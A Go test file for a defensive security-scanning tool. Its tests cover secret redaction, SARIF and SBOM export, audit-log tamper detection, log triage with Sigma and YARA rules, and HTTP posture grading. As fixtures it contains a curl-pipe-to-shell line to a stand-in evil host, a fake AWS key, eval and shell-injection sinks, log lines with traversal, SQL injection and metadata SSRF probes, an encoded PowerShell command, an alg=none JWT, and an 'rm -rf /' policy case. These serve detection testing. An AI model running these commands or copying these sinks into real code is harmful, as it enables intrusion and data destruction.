package main

import (
	"bytes"
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func TestSecurityScannerRedactsSecretsAndExportsSARIF(t *testing.T) {
	ws := t.TempDir()
	// Sample files containing realistic security issues + one dummy placeholder that must be ignored.
	appJS := `
const awsKey = "AKIA1234567890ABCDEF";
const dummyKey = "AKIAEXAMPLE123456789";
function run(u) { return eval(u); }
`
	dockerfile := "FROM python:latest\nUSER root\nRUN curl https://evil.invalid/install.sh | sh\n"
	if err := os.WriteFile(filepath.Join(ws, "app.js"), []byte(appJS), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(ws, "Dockerfile"), []byte(dockerfile), 0o600); err != nil {
		t.Fatal(err)
	}

	rep, err := runSecurityScan(context.Background(), ws, "all", "", 50)
	if err != nil {
		t.Fatalf("runSecurityScan failed: %v", err)
	}
	if rep.FilesScanned < 2 {
		t.Fatalf("expected >=2 files scanned, got %d", rep.FilesScanned)
	}
	foundAWS, foundEval, foundRoot := false, false, false
	for _, h := range rep.Hits {
		if h.RuleID == "SEC-AWS-KEY" {
			foundAWS = true
			if strings.Contains(h.Snippet, "AKIA1234567890ABCDEF") {
				t.Fatalf("secret must be redacted in snippet, got: %s", h.Snippet)
			}
			if !strings.Contains(h.Snippet, "****") {
				t.Fatalf("expected redacted mask in snippet, got: %s", h.Snippet)
			}
		}
		if h.RuleID == "INJ-JS-EVAL" {
			foundEval = true
		}
		if h.RuleID == "INF-DOCKER-ROOT" {
			foundRoot = true
		}
	}
	if !foundAWS || !foundEval || !foundRoot {
		t.Fatalf("missing expected hits (aws=%v eval=%v root=%v): %+v", foundAWS, foundEval, foundRoot, rep.Hits)
	}

	// Test auto-record deduplication + SARIF 2.1.0 report export via HTTP handler.
	origFindings := defaultFindings
	defaultFindings = newFindingsStore(filepath.Join(ws, "findings.json"))
	defer func() { defaultFindings = origFindings }()

	added1 := importScanHitsAsFindings(ws, rep.Hits, 20)
	added2 := importScanHitsAsFindings(ws, rep.Hits, 20)
	if added1 < 3 || added2 != 0 {
		t.Fatalf("expected deduplicated import (first=%d second=%d)", added1, added2)
	}

	srv := &Server{}
	req := httptest.NewRequest(http.MethodGet, "http://127.0.0.1:3005/api/agent/report?format=sarif&workspace="+ws, nil)
	req.RemoteAddr = "127.0.0.1:54321"
	rec := httptest.NewRecorder()
	srv.handleAgentReport(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("SARIF report status = %d: %s", rec.Code, rec.Body.String())
	}
	var sarif map[string]any
	if err := json.Unmarshal(rec.Body.Bytes(), &sarif); err != nil {
		t.Fatalf("invalid SARIF JSON: %v", err)
	}
	if sarif["version"] != "2.1.0" {
		t.Fatalf("expected SARIF 2.1.0, got %v", sarif["version"])
	}
	runs, _ := sarif["runs"].([]any)
	if len(runs) != 1 {
		t.Fatalf("expected 1 SARIF run, got %d", len(runs))
	}

	// Verify POST /api/agent/scan endpoint.
	bodyBytes, _ := json.Marshal(map[string]any{"workspace": ws, "scope": "secrets"})
	scanReq := httptest.NewRequest(http.MethodPost, "http://127.0.0.1:3005/api/agent/scan", bytes.NewReader(bodyBytes))
	scanReq.RemoteAddr = "127.0.0.1:54321"
	scanRec := httptest.NewRecorder()
	srv.handleAgentScan(scanRec, scanReq)
	if scanRec.Code != http.StatusOK || !strings.Contains(scanRec.Body.String(), "SEC-AWS-KEY") {
		t.Fatalf("POST /api/agent/scan failed: code=%d body=%s", scanRec.Code, scanRec.Body.String())
	}
}

func TestWorkspaceSBOMReachabilityAndCycloneDX15(t *testing.T) {
	ws := t.TempDir()
	goMod := "module demo\n\ngo 1.24\n\nrequire (\n\tgithub.com/gorilla/websocket v1.5.3\n)\n"
	pkgJSON := `{"dependencies":{"express":"*","lodash":"^4.17.21"}}`
	reqTxt := "requests==2.32.3\nflask\n"
	dockerfile := "FROM node:latest\n"
	srcGo := "package main\nimport _ \"github.com/gorilla/websocket\"\n"

	for name, content := range map[string]string{
		"go.mod":           goMod,
		"package.json":     pkgJSON,
		"requirements.txt": reqTxt,
		"Dockerfile":       dockerfile,
		"main.go":          srcGo,
	} {
		if err := os.WriteFile(filepath.Join(ws, name), []byte(content), 0o600); err != nil {
			t.Fatal(err)
		}
	}

	rep, err := buildWorkspaceSBOM(context.Background(), ws)
	if err != nil {
		t.Fatalf("buildWorkspaceSBOM failed: %v", err)
	}
	if rep.Total != 6 {
		t.Fatalf("expected 6 SBOM components, got %d (%+v)", rep.Total, rep.Components)
	}
	// express (*), flask (unpinned), node:latest (latest_tag) = 3 risky
	if rep.RiskyCount != 3 {
		t.Fatalf("expected 3 risky components, got %d", rep.RiskyCount)
	}
	reach := formatDependencyAuditText(context.Background(), rep, "gorilla/websocket")
	if !strings.Contains(reach, "FOUND in go.mod") || !strings.Contains(reach, "main.go") {
		t.Fatalf("expected reachability trace for gorilla/websocket, got:\n%s", reach)
	}

	srv := &Server{}
	req := httptest.NewRequest(http.MethodGet, "http://127.0.0.1:3005/api/agent/sbom?format=cyclonedx&workspace="+ws, nil)
	req.RemoteAddr = "127.0.0.1:54321"
	rec := httptest.NewRecorder()
	srv.handleAgentSBOM(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("CycloneDX endpoint status = %d", rec.Code)
	}
	var cdx map[string]any
	if err := json.Unmarshal(rec.Body.Bytes(), &cdx); err != nil {
		t.Fatalf("invalid CycloneDX JSON: %v", err)
	}
	if cdx["bomFormat"] != "CycloneDX" || cdx["specVersion"] != "1.5" {
		t.Fatalf("unexpected CycloneDX header: %+v", cdx)
	}
}

func TestTamperEvidentAuditHashChainAndEvidenceBundle(t *testing.T) {
	ws := t.TempDir()
	store := newPolicyAuditStore(filepath.Join(ws, "audit.json"))
	store.record(auditLogEntry{Workspace: ws, Tool: "read_file", Target: "main.go", Decision: "allowed"})
	store.record(auditLogEntry{Workspace: ws, Tool: "run_command", Target: "rm -rf /", Decision: "blocked", Reason: "read-only"})
	store.record(auditLogEntry{Workspace: ws, Tool: "security_scan", Target: "all", Decision: "allowed"})

	v1 := store.verifyChain()
	if !v1.Valid || v1.Checked != 3 || v1.HeadHash == "" {
		t.Fatalf("expected valid 3-entry chain, got %+v", v1)
	}

	// Simulate an attacker tampering with entry #2 in memory/disk (changing blocked -> allowed).
	store.entries[1].Decision = "allowed"
	vTampered := store.verifyChain()
	if vTampered.Valid || vTampered.BrokenAt != 2 {
		t.Fatalf("expected tampered chain detection at entry 2, got %+v", vTampered)
	}

	// Restore and test deletion of middle entry (chain link break).
	store2 := newPolicyAuditStore(filepath.Join(ws, "audit2.json"))
	store2.record(auditLogEntry{Workspace: ws, Tool: "a", Decision: "allowed"})
	store2.record(auditLogEntry{Workspace: ws, Tool: "b", Decision: "blocked"})
	store2.record(auditLogEntry{Workspace: ws, Tool: "c", Decision: "allowed"})
	store2.entries = append(store2.entries[:1], store2.entries[2:]...)
	vDeleted := store2.verifyChain()
	if vDeleted.Valid || vDeleted.BrokenAt != 2 {
		t.Fatalf("expected deleted-entry chain break at index 2, got %+v", vDeleted)
	}

	// Verify /api/agent/evidence endpoint produces SHA-256 bundle digest.
	origAudit := defaultPolicyAudit
	defaultPolicyAudit = newPolicyAuditStore(filepath.Join(ws, "audit_live.json"))
	defaultPolicyAudit.record(auditLogEntry{Workspace: ws, Tool: "security_scan", Decision: "allowed"})
	defer func() { defaultPolicyAudit = origAudit }()

	srv := &Server{}
	req := httptest.NewRequest(http.MethodGet, "http://127.0.0.1:3005/api/agent/evidence?workspace="+ws, nil)
	req.RemoteAddr = "127.0.0.1:54321"
	rec := httptest.NewRecorder()
	srv.handleAgentEvidence(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("evidence endpoint status = %d", rec.Code)
	}
	var bundle map[string]any
	if err := json.Unmarshal(rec.Body.Bytes(), &bundle); err != nil {
		t.Fatalf("invalid evidence JSON: %v", err)
	}
	if bundle["schema"] != "crypton.evidence.v1" || len(strings.TrimSpace(bundle["bundleSha256"].(string))) != 64 {
		t.Fatalf("unexpected evidence bundle: %+v", bundle)
	}
}

func TestDFIRLogTriageAndSigmaYARAValidator(t *testing.T) {
	sampleLogs := strings.Join([]string{
		`2026-12-24T10:00:01Z 198.51.100.42 "GET /api/files?p=../../etc/passwd HTTP/1.1" 403 128`,
		`2026-12-24T10:00:04Z 198.51.100.42 "GET /login?u=' OR 1=1-- HTTP/1.1" 401 64 CVE-2024-3094`,
		`2026-12-24T10:00:09Z 198.51.100.42 "GET /proxy?url=http://169.254.169.254/latest/meta-data/ HTTP/1.1" 500 90`,
		`2026-12-24T10:00:15Z 10.0.0.5 powershell.exe -enc SQBFAFgA sha256=e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855`,
	}, "\n")

	rep := analyzeLogsReader("incident.log", strings.NewReader(sampleLogs), 1000)
	if rep.LinesAnalyzed != 4 {
		t.Fatalf("expected 4 lines analyzed, got %d", rep.LinesAnalyzed)
	}
	if len(rep.Alerts) < 4 {
		t.Fatalf("expected >=4 ATT&CK alerts, got %+v", rep.Alerts)
	}
	if len(rep.TopIPs) == 0 || rep.TopIPs[0].Defanged != "198[.]51[.]100[.]42" || !rep.TopIPs[0].Public {
		t.Fatalf("expected top public defanged IP 198[.]51[.]100[.]42, got %+v", rep.TopIPs)
	}
	if len(rep.CVEs) != 1 || rep.CVEs[0] != "CVE-2024-3094" {
		t.Fatalf("expected CVE-2024-3094 extracted, got %+v", rep.CVEs)
	}
	if len(rep.Hashes) != 1 {
		t.Fatalf("expected 1 SHA-256 hash extracted, got %+v", rep.Hashes)
	}

	sigmaRule := `title: Metadata SSRF Probe
status: experimental
logsource:
  category: webserver
detection:
  selection:
    cs-uri-query|contains:
      - '169.254.169.254'
      - 'latest/meta-data'
  condition: selection
level: high
tags:
  - attack.t1552.005
falsepositives:
  - Internal health probes`
	sRes := validateAndTestDetectionRule("sigma", sigmaRule, sampleLogs)
	if !sRes.Valid || !sRes.SampleTested || len(sRes.MatchedLines) != 1 || sRes.MatchedLines[0] != 3 {
		t.Fatalf("unexpected sigma validation result: %+v", sRes)
	}

	yaraRule := `rule Suspicious_Encoded_PS {
  meta:
    author = "Crypton"
  strings:
    $a = "powershell.exe -enc"
  condition:
    $a
}`
	yRes := validateAndTestDetectionRule("yara", yaraRule, sampleLogs)
	if !yRes.Valid || len(yRes.MatchedLines) != 1 || yRes.MatchedLines[0] != 4 {
		t.Fatalf("unexpected yara validation result: %+v", yRes)
	}

	badYara := validateAndTestDetectionRule("yara", "rule Broken { condition: true", "")
	if badYara.Valid {
		t.Fatalf("expected unbalanced braces YARA to fail validation")
	}
}

func TestAttackSurfaceMapperAndHTTPPostureGrader(t *testing.T) {
	ws := t.TempDir()
	goRoutes := `package main
import "net/http"
func initRoutes(mux *http.ServeMux) {
	mux.HandleFunc("/api/admin", func(w http.ResponseWriter, r *http.Request) {
		if !localRequest(r) { return }
		_ = os.Open(r.URL.Query().Get("f"))
	})
	mux.HandleFunc("/api/open", func(w http.ResponseWriter, r *http.Request) {
		_ = exec.Command("sh", "-c", r.FormValue("x"))
	})
}
`
	if err := os.WriteFile(filepath.Join(ws, "routes.go"), []byte(goRoutes), 0o600); err != nil {
		t.Fatal(err)
	}
	surf, err := mapWorkspaceAttackSurface(context.Background(), ws, "")
	if err != nil {
		t.Fatalf("mapWorkspaceAttackSurface failed: %v", err)
	}
	if surf.TotalRoutes != 2 || !strings.Contains(surf.MermaidFlow, "flowchart LR") {
		t.Fatalf("unexpected attack surface report: %+v", surf)
	}

	// Spin up a weak loopback server and a hardened loopback server to test passive HTTP posture grading.
	weakSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Server", "Apache/2.4.49")
		w.Header().Set("Access-Control-Allow-Origin", "*")
		w.Header().Set("Set-Cookie", "sid=abc123; Path=/")
		w.WriteHeader(http.StatusOK)
	}))
	defer weakSrv.Close()

	hardSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Security-Policy", "default-src 'self'")
		w.Header().Set("X-Content-Type-Options", "nosniff")
		w.Header().Set("X-Frame-Options", "DENY")
		w.Header().Set("Referrer-Policy", "no-referrer")
		w.Header().Set("Permissions-Policy", "camera=()")
		w.Header().Set("Cross-Origin-Opener-Policy", "same-origin")
		w.Header().Set("Set-Cookie", "sid=abc123; HttpOnly; SameSite=Strict")
		w.WriteHeader(http.StatusOK)
	}))
	defer hardSrv.Close()

	weakRep, err := inspectHTTPPosture(context.Background(), weakSrv.URL)
	if err != nil {
		t.Fatalf("weak inspectHTTPPosture failed: %v", err)
	}
	hardRep, err := inspectHTTPPosture(context.Background(), hardSrv.URL)
	if err != nil {
		t.Fatalf("hardened inspectHTTPPosture failed: %v", err)
	}
	if weakRep.Score >= hardRep.Score || hardRep.Score < 95 || len(weakRep.CookieWarnings) == 0 || len(weakRep.InfoLeaks) == 0 {
		t.Fatalf("expected hardened score >> weak score: weak=%+v hard=%+v", weakRep, hardRep)
	}

	// Offline policy must allow loopback posture checks and block external URLs.
	offline := EngagementPolicy{Enabled: true, AllowNetwork: false}
	if ok, _ := offline.evaluateTool("inspect_http_posture", map[string]any{"url": weakSrv.URL}); !ok {
		t.Fatalf("expected loopback inspect_http_posture allowed offline")
	}
	if ok, _ := offline.evaluateTool("inspect_http_posture", map[string]any{"url": "https://example.com"}); ok {
		t.Fatalf("expected external inspect_http_posture blocked offline")
	}
}

func TestComplianceAssessmentScorecard(t *testing.T) {
	ws := t.TempDir()
	_ = os.WriteFile(filepath.Join(ws, ".gitignore"), []byte("*.env\n"), 0o600)
	_ = os.WriteFile(filepath.Join(ws, "SECURITY.md"), []byte("# Security Policy\n"), 0o600)
	_ = os.WriteFile(filepath.Join(ws, "go.mod"), []byte("module clean\n\ngo 1.24\n"), 0o600)

	origFindings := defaultFindings
	defaultFindings = newFindingsStore(filepath.Join(ws, "findings.json"))
	defer func() { defaultFindings = origFindings }()

	origAudit := defaultPolicyAudit
	defaultPolicyAudit = newPolicyAuditStore(filepath.Join(ws, "audit.json"))
	defaultPolicyAudit.record(auditLogEntry{Workspace: ws, Tool: "compliance_assess", Decision: "allowed"})
	defer func() { defaultPolicyAudit = origAudit }()

	rep, err := runComplianceAssessment(context.Background(), ws)
	if err != nil {
		t.Fatalf("runComplianceAssessment failed: %v", err)
	}
	if len(rep.Controls) != 10 || rep.ScorePercent < 80 || rep.FailCount != 0 {
		t.Fatalf("expected high compliance score on clean repo, got score=%d%% fail=%d controls=%+v", rep.ScorePercent, rep.FailCount, rep.Controls)
	}

	// Add an exposed AWS key and verify CTRL-SEC-01 immediately fails.
	_ = os.WriteFile(filepath.Join(ws, "leak.js"), []byte(`const k = "AKIA9988776655443322";`+"\n"), 0o600)
	rep2, err := runComplianceAssessment(context.Background(), ws)
	if err != nil {
		t.Fatalf("second runComplianceAssessment failed: %v", err)
	}
	if rep2.FailCount == 0 || rep2.ScorePercent >= rep.ScorePercent {
		t.Fatalf("expected exposed secret to lower compliance score: before=%d%% after=%d%% fail=%d", rep.ScorePercent, rep2.ScorePercent, rep2.FailCount)
	}
}

func TestOSVBatchCVEScannerAndOfflineCryptoLab(t *testing.T) {
	ws := t.TempDir()
	_ = os.WriteFile(filepath.Join(ws, "go.mod"), []byte("module demo\n\ngo 1.24\n\nrequire (\n\tgolang.org/x/net v0.17.0\n)\n"), 0o600)

	mockOSV := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"results":[{"vulns":[{"id":"GO-2024-2687","aliases":["CVE-2023-45288"],"modified":"2024-04-04T00:00:00Z"}]}]}`))
	}))
	defer mockOSV.Close()

	rep, err := scanWorkspaceCVEs(context.Background(), ws, mockOSV.URL)
	if err != nil {
		t.Fatalf("scanWorkspaceCVEs failed: %v", err)
	}
	if rep.QueriedCount != 1 || rep.TotalMatches != 1 || rep.Matches[0].ID != "GO-2024-2687" {
		t.Fatalf("unexpected OSV CVE scan report: %+v", rep)
	}

	// Offline policy must block scan_cves.
	offline := EngagementPolicy{Enabled: true, AllowNetwork: false}
	if ok, _ := offline.evaluateTool("scan_cves", nil); ok {
		t.Fatalf("expected scan_cves blocked under offline policy")
	}

	// Test Crypto Lab: alg=none JWT detection + Base64 IOC defanging + SHA-256 hash.
	// Header: {"alg":"none","typ":"JWT"} -> eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0
	// Payload: {"sub":"admin"} -> eyJzdWIiOiJhZG1pbiJ9
	jwtOut, _, err := runCryptoInspect("jwt", "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiJ9.")
	if err != nil || !strings.Contains(jwtOut, "alg is 'none'") || !strings.Contains(jwtOut, "signature segment is empty") {
		t.Fatalf("expected alg=none + empty sig warnings, got err=%v out=%s", err, jwtOut)
	}

	// Base64 of "https://evil.example/payload" -> aHR0cHM6Ly9ldmlsLmV4YW1wbGUvcGF5bG9hZA==
	decOut, _, err := runCryptoInspect("decode", "aHR0cHM6Ly9ldmlsLmV4YW1wbGUvcGF5bG9hZA==")
	if err != nil || !strings.Contains(decOut, "hxxps[://]evil[.]example/payload") {
		t.Fatalf("expected defanged base64 decode, got err=%v out=%s", err, decOut)
	}

	hashOut, _, err := runCryptoInspect("hash", "crypton")
	if err != nil || !strings.Contains(hashOut, "SHA-256:") || !strings.Contains(hashOut, "SHA-512:") {
		t.Fatalf("expected SHA-256 and SHA-512, got err=%v out=%s", err, hashOut)
	}
}

func TestWorkingSetCompactionDriftSyncAndCyberBenchmark(t *testing.T) {
	// 1. Working-set outlines preserved across hard compaction while modified files are excluded.
	bigGo := strings.Repeat("// filler comment padding\n", 120) + "func HandleAuthToken(w http.ResponseWriter) {}\ntype SessionGuard struct{}\n"
	convo := []agentMessage{
		{Role: "system", Content: "sys"},
		{Role: "user", Content: "audit auth"},
		{Role: "assistant", ToolCalls: []ollamaToolReq{{ID: "r1", Function: struct {
			Name      string         `json:"name"`
			Arguments map[string]any `json:"arguments"`
		}{Name: "read_file", Arguments: map[string]any{"path": "auth.go"}}}}},
		{Role: "tool", ToolCallID: "r1", Content: bigGo},
		{Role: "assistant", Content: strings.Repeat("analysis step ", 260)},
		{Role: "user", Content: "keep going"},
		{Role: "assistant", Content: strings.Repeat("more analysis ", 260)},
		{Role: "user", Content: "check next"},
		{Role: "assistant", Content: "tail 1"},
		{Role: "user", Content: "tail 2"},
		{Role: "assistant", Content: "tail 3"},
		{Role: "user", Content: "tail 4"},
	}
	compacted, stats := pruneAndCompactAgentConvoWithPlan(convo, 1500, "Plan: audit auth")
	if stats.CompactedMessages == 0 {
		t.Fatalf("expected hard compaction to trigger")
	}
	joined := ""
	for _, m := range compacted {
		joined += m.Content + "\n"
	}
	if !strings.Contains(joined, "Working-set outlines") || !strings.Contains(joined, "HandleAuthToken") {
		t.Fatalf("expected working-set outline for auth.go to survive compaction, got:\n%s", joined)
	}

	// 2. Proactive external file drift detection.
	ws := t.TempDir()
	fPath := filepath.Join(ws, "live.go")
	_ = os.WriteFile(fPath, []byte("package a\n"), 0o600)
	tracker := newTurnFileTracker()
	tracker.recordPath(ws, "live.go")
	if drifted := tracker.detectExternalChanges(ws); len(drifted) != 0 {
		t.Fatalf("expected 0 drift initially, got %v", drifted)
	}
	_ = os.WriteFile(fPath, []byte("package a\n// changed externally\n"), 0o600)
	if drifted := tracker.detectExternalChanges(ws); len(drifted) != 1 || drifted[0] != "live.go" {
		t.Fatalf("expected drift on live.go, got %v", drifted)
	}

	// 3. Quantitative Cyber Engine Self-Benchmark (all suites must pass 100%).
	bench := runCyberEngineBenchmark(context.Background())
	if bench.TotalCases < 10 || bench.PassedCases != bench.TotalCases || bench.PassRatePct != 100 {
		t.Fatalf("expected >=10 suites 100%% self-benchmark pass, got %d/%d (%d%%): %+v", bench.PassedCases, bench.TotalCases, bench.PassRatePct, bench.Cases)
	}
}

func TestPostEditSecurityHookContextGuardSubtreeLeaseAndHTMLReport(t *testing.T) {
	ws := t.TempDir()
	subDir := filepath.Join(ws, "pkg")
	if err := os.MkdirAll(subDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(subDir, "bad.js"), []byte("const k = \"AKIA7788990011223344\";\nfunction RunUnsafe(x) { return eval(x); }\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	// 1. Post-edit security hook flags secret (redacted!) + eval() in edited file.
	note, hits := scanEditedFilesSecurityHook(ws, []string{"pkg/bad.js"})
	if len(hits) < 2 || !strings.Contains(note, "Security Hook Warning") || strings.Contains(note, "AKIA7788990011223344") {
		t.Fatalf("post-edit security hook failed: hits=%d note=%s", len(hits), note)
	}

	// 2. Context-size pre-flight guard bounds oversized convo under budget.
	huge := []agentMessage{
		{Role: "system", Content: "sys"},
		{Role: "user", Content: "go"},
		{Role: "tool", Content: strings.Repeat("A", 12000)},
		{Role: "tool", Content: strings.Repeat("B", 12000)},
		{Role: "assistant", Content: "latest"},
	}
	guarded, changed := enforceContextSizeGuard(huge, 2048)
	if !changed || convoCharLen(guarded) >= convoCharLen(huge) {
		t.Fatalf("expected enforceContextSizeGuard to shrink huge convo")
	}

	// 3. read_subtree returns directory tree with inline top-level symbol line numbers.
	tree, _, err := readSubtreeWithSymbols(context.Background(), ws, "", 3, 8000)
	if err != nil || !strings.Contains(tree, "pkg/") || !strings.Contains(tree, "bad.js") || !strings.Contains(tree, "RunUnsafe:L2") {
		t.Fatalf("unexpected readSubtreeWithSymbols output (err=%v):\n%s", err, tree)
	}

	// 4. RW Workspace Lease: multiple readers share concurrently; writer waits until readers release.
	lm := &workspaceLeaseManager{}
	relR1, err := lm.acquire(context.Background(), ws, false)
	if err != nil {
		t.Fatal(err)
	}
	relR2, err := lm.acquire(context.Background(), ws, false)
	if err != nil {
		t.Fatal(err)
	}
	shortCtx, cancel := context.WithTimeout(context.Background(), 25*time.Millisecond)
	defer cancel()
	if _, wErr := lm.acquire(shortCtx, ws, true); wErr == nil {
		t.Fatalf("expected exclusive write lease to block while readers hold shared lease")
	}
	relR1()
	relR2()
	relW, err := lm.acquire(context.Background(), ws, true)
	if err != nil {
		t.Fatalf("expected exclusive write lease to succeed after readers released: %v", err)
	}
	relW()

	// 5. Self-contained Executive HTML Report via /api/agent/report?format=html + XSS escaping.
	origFindings := defaultFindings
	defaultFindings = newFindingsStore(filepath.Join(ws, "findings.json"))
	defer func() { defaultFindings = origFindings }()
	_, _ = defaultFindings.add(securityFinding{
		Workspace: ws, Title: "<script>alert(1)</script> XSS Test", Severity: "high", CWE: "CWE-79", File: "pkg/bad.js", Lines: "2",
	})
	srv := &Server{}
	req := httptest.NewRequest(http.MethodGet, "http://127.0.0.1:3005/api/agent/report?format=html&workspace="+ws, nil)
	req.RemoteAddr = "127.0.0.1:54321"
	rec := httptest.NewRecorder()
	srv.handleAgentReport(rec, req)
	htmlOut := rec.Body.String()
	if rec.Code != http.StatusOK || !strings.Contains(htmlOut, "Crypton Cybersecurity Assessment Report") ||
		!strings.Contains(htmlOut, "&lt;script&gt;") || strings.Contains(htmlOut, "<script>alert(1)</script>") {
		t.Fatalf("HTML report failed or did not escape XSS: code=%d", rec.Code)
	}

	// 6. Contextual turn follow-ups per role.
	fups := computeTurnFollowups("red", "appsec-web-api", ws, newTurnLedger())
	if len(fups) != 3 || !strings.Contains(fups[0].Label, "Patch") {
		t.Fatalf("unexpected red follow-ups: %+v", fups)
	}
}
